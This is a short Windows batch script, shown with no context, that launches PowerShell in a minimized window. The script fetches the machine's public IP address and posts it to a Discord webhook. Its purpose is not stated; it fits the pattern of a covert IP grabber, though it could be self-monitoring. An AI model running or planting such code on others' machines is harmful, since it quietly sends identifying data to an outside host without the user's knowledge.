@echo off
powershell -WindowStyle Minimized -Command "$ip=Invoke-RestMethod 'https://api.ipify.org'; Invoke-RestMethod -Uri 'https://discord.com/api/webhooks/...' -Method Post -Body (@{content='Public IP: '+$ip} | ConvertTo-Json) -ContentType 'application/json'"
